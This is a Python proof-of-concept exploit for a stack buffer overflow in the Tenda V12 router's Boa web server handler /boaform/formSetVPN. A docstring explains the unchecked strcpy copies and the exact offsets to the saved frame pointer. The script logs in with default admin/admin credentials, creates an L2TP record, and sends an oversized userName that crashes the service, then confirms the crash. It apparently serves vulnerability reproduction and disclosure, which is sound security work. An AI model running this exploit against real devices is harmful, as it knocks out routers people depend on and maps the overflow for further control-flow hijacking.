#!/usr/bin/env python3
"""VULN-v12-bof3-formsetvpn -- Tenda V12 V56.1.1.11 /boaform/formSetVPN stack buffer overflow.

Component: vendor Boa (Boa/0.93.15, /bin/boa, unmodified MIPS32 big-endian binary)
Handler  : formSetVPN @ 0x43d434 (URL /boaform/formSetVPN)

Root cause (static, from work/rootfs/bin/boa):
  With clientType=l2tp (0x43d6d0 strcmp(..., "pptp") != 0 -> 0x43dafc -> the L2TP
  block) the handler reads the existing L2TP VPN record from MIB chain 0x190 with
  mib_chain_get(0x190, 0, fp+0x178) and copies each changed string field over the
  local record copy with strcpy(), with no length check:

     0x43dda0  strcpy(fp+0x180, server)    ; server   (0x178 + 0x08)
     0x43ddfc  strcpy(fp+0x21a, userName)  ; userName (0x178 + 0xa2)
     0x43de58  strcpy(fp+0x239, password)  ; password (0x178 + 0xc1)

  Each copy is guarded only by strcmp(entry_field, new_value) != 0 (i.e. "changed").
  (The pptp block at 0x43d8c0..0x43da3c uses chain 0x18f and the same offsets from
  fp+0xb0; it needs a pptp entry in chain 0x18f.)

  formSetVPN allocates a 0x2b8-byte frame:
      0x43d440  addiu $sp, $sp, -0x2b8
      0x43d444  sw    $ra, 0x2b4($sp)
      0x43d448  sw    $fp, 0x2b0($sp)
      0x43d44c  sw    $s0, 0x2ac($sp)
  so the saved $fp ($fp+0x2b0) is at these distances from each copy destination:
     server   : 0x2b0 - 0x180 = 0x130 = 304 bytes
     userName : 0x2b0 - 0x21a = 0x096 = 150 bytes
     password : 0x2b0 - 0x239 = 0x077 = 119 bytes
  (saved $ra at 0x2b4 is 4 bytes further in each case)

Reachability scaffold (all plain HTTP requests on the device API, no container prep):
  * formSetVPN only edits an EXISTING L2TP record: mib_chain_get(0x190, 0, ...)
    returning 0 leads to "Configuration error, please try again!".
    A request to /boaform/formL2TP with addL2TP=1&server=...&username=...&password=...
    creates that record (mib_chain_add on 0x190).  This PoC sends that request first.
  * clientType must be "l2tp" (the pptp value takes the other branch and needs a
    chain 0x18f entry).
  * server/userName/password must all be non-empty (0x43d640..0x43d668 check).

Observed on this image (fresh container):
  after the formL2TP add request:
    formSetVPN clientType=l2tp, short fields      -> HTTP 200 {"errCode":0}, Boa alive
    userName=149                                   -> HTTP 200 {"errCode":0}, Boa alive
    userName=150                                   -> connection closed, Boa dead
  isolated runs (fresh container per value):
    password 118 alive / 119 crash;  server 303 alive / 304 crash

The handler requires an admin session (Boa "Auth /boaform/admin" gate, IP-tracked).

Usage:
    python3 poc/vuln-v12-bof3-formsetvpn.py --target http://127.0.0.1:56937

Every request carries the X-Repro-Nonce header (from $REPRO_NONCE).
"""
import argparse
import json
import os
import socket
import sys
import traceback
import urllib.parse

DEFAULT_USER = "admin"
DEFAULT_PASS = "admin"

PATH = "/boaform/formSetVPN"
L2TP_PATH = "/boaform/formL2TP"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class Resp:
    def __init__(self, raw):
        self.raw = raw
        self.status = None
        self.headers = {}
        self.body = raw
        if raw.startswith(b"HTTP/"):
            head, _, body = raw.partition(b"\r\n\r\n")
            self.body = body
            lines = head.split(b"\r\n")
            parts = lines[0].split(b" ")
            if len(parts) >= 2 and parts[1].isdigit():
                self.status = int(parts[1])
            for ln in lines[1:]:
                if b":" in ln:
                    k, v = ln.split(b":", 1)
                    self.headers[k.decode("latin1").strip().lower()] = \
                        v.decode("latin1").strip()

    @property
    def location(self):
        return self.headers.get("location", "")

    def text(self, limit=200):
        return self.body[:limit].decode("latin1", "replace").replace("\n", " ")


def http_raw(host, port, method, path, headers=None, body=b"", timeout=8):
    hdrs = {"Host": "%s:%s" % (host, port), "Connection": "close"}
    if nonce():
        hdrs["X-Repro-Nonce"] = nonce()
    for k, v in (headers or {}).items():
        hdrs[k] = v
    if body:
        hdrs["Content-Length"] = str(len(body))
    req = ("%s %s HTTP/1.0\r\n" % (method, path)).encode("latin1")
    for k, v in hdrs.items():
        req += ("%s: %s\r\n" % (k, v)).encode("latin1")
    req += b"\r\n" + body
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            s.settimeout(timeout)
            s.sendall(req)
            data = b""
            while True:
                try:
                    chunk = s.recv(65536)
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
        return Resp(data), None
    except Exception as e:
        return None, "%s: %s" % (type(e).__name__, e)


def post_form(host, port, path, fields, timeout=10):
    body = urllib.parse.urlencode(fields, encoding="latin1").encode("latin1")
    return http_raw(host, port, "POST", path,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                    body=body, timeout=timeout)


def login(host, port, user, password):
    return post_form(host, port, "/boaform/admin/formLogin",
                     {"save": "Login", "username": user, "password": password,
                      "timezone": "0", "dst_enabled": "0",
                      "submit-url": "/admin/login.asp"})


def is_alive(host, port, timeout=2.0):
    r, err = http_raw(host, port, "GET", "/admin/login.asp", timeout=timeout)
    return bool(r is not None and r.status == 200)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


# Distances from each strcpy destination to the saved $fp slot ($fp+0x2b0).
OFF_SAVED_FP_SERVER = 0x2b0 - 0x180      # 304
OFF_SAVED_FP_USERNAME = 0x2b0 - 0x21a    # 150
OFF_SAVED_FP_PASSWORD = 0x2b0 - 0x239    # 119


def vpn_fields(**kw):
    d = {"clientEn": "1", "clientType": "l2tp", "server": "1.2.3.4",
         "userName": "u1", "password": "p1", "defGateway": "0.0.0.0"}
    d.update(kw)
    return d


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--user", default=DEFAULT_USER)
    ap.add_argument("--password", default=DEFAULT_PASS)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if "://" in host:
        host = host.split("://", 1)[1]
    if port is None and host.count(":") == 1:
        host, p = host.rsplit(":", 1)
        port = int(p)
    if port is None:
        port = 80
    host = host.strip("/")
    print("target=%s port=%s path=%s" % (host, port, PATH))

    checks = Checks()

    if not checks.add("基线：/admin/login.asp HTTP 200（Boa 在线）", is_alive(host, port)):
        finish("FAIL", "Boa 未在 %s:%s 响应登录页（服务未就绪或已崩溃）" % (host, port))

    r, err = login(host, port, args.user, args.password)
    st = r.status if r is not None else 0
    checks.add("登录 admin/admin 成功",
               r is not None and st in (200, 301, 302),
               "HTTP %s location=%s %s" % (st, r.location if r else "", err or ""))

    # --- scaffold: create the L2TP record (chain 0x190) formSetVPN edits -----
    r, err = post_form(host, port, L2TP_PATH,
                       {"addL2TP": "1", "server": "1.2.3.4",
                        "username": "u", "password": "p"})
    st = r.status if r is not None else 0
    ok = (r is not None and st == 200 and is_alive(host, port))
    checks.add("前置（设备 API，非容器预置）：formL2TP 添加一条 L2TP 记录 → 200 且 Boa 存活",
               ok, "HTTP %s body=%r %s" % (st, r.text(80) if r else "", err or ""))

    # --- control 1: normal edit of the existing L2TP record ------------------
    r, err = post_form(host, port, PATH, vpn_fields())
    st = r.status if r is not None else 0
    ok = (r is not None and st == 200 and b"errCode" in r.body and is_alive(host, port))
    checks.add("对照 1：formSetVPN clientType=l2tp 短值 → 200 errCode 0 且 Boa 存活",
               ok, "HTTP %s body=%r %s" % (st, r.text(80) if r else "", err or ""))

    # --- control 2: userName boundary-1 (149) -> 200, alive ------------------
    r, err = post_form(host, port, PATH, vpn_fields(userName="A" * (OFF_SAVED_FP_USERNAME - 1)))
    st = r.status if r is not None else 0
    ok = (r is not None and st == 200 and is_alive(host, port))
    checks.add("对照 2：userName=%d 字节（差 1 字节到 saved $fp）→ 200 且 Boa 存活" % (OFF_SAVED_FP_USERNAME - 1),
               ok, "HTTP %s body=%r %s" % (st, r.text(80) if r else "", err or ""))

    # --- trigger: userName = 150 -> NUL on saved $fp ------------------------
    r, err = post_form(host, port, PATH, vpn_fields(userName="A" * OFF_SAVED_FP_USERNAME))
    st = r.status if r is not None else 0
    closed = (r is None) or (st is None) or (st == 0)
    checks.add("触发：userName=%d 字节（NUL 落在 saved $fp@fp+0x2b0）→ 连接无响应断开" % OFF_SAVED_FP_USERNAME,
               closed, "status=%s raw=%d err=%s" % (st, len(r.raw) if r else 0, err or ""))

    dead = True
    probe = []
    for _ in range(3):
        if is_alive(host, port, timeout=1.5):
            dead = False
            probe.append("alive")
            break
        probe.append("connect-failed")
    checks.add("触发后 Boa 进程死亡（随后的 /admin/login.asp 连接失败）", dead,
               "probes=%s" % ",".join(probe))

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    ok = checks.all_ok
    evidence = (
        "formSetVPN clientType=l2tp: strcpy@0x43ddfc(fp+0x21a,'userName') threshold=150; "
        "also strcpy@0x43dda0(fp+0x180,'server') threshold=304 and strcpy@0x43de58(fp+0x239,'password') threshold=119 "
        "(frame=0x2b8 saved $fp@0x2b0); needs an existing chain-0x190 L2TP record (created by a prior "
        "formL2TP addL2TP=1 request); control short/149B -> HTTP 200 errCode 0 alive; trigger userName=150B -> "
        "connection closed, later GET /admin/login.asp connect-failed (Boa dead)"
    )
    finish("PASS" if ok else "FAIL", evidence if ok else
           "formSetVPN overflow check failed: " + "; ".join(
               i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
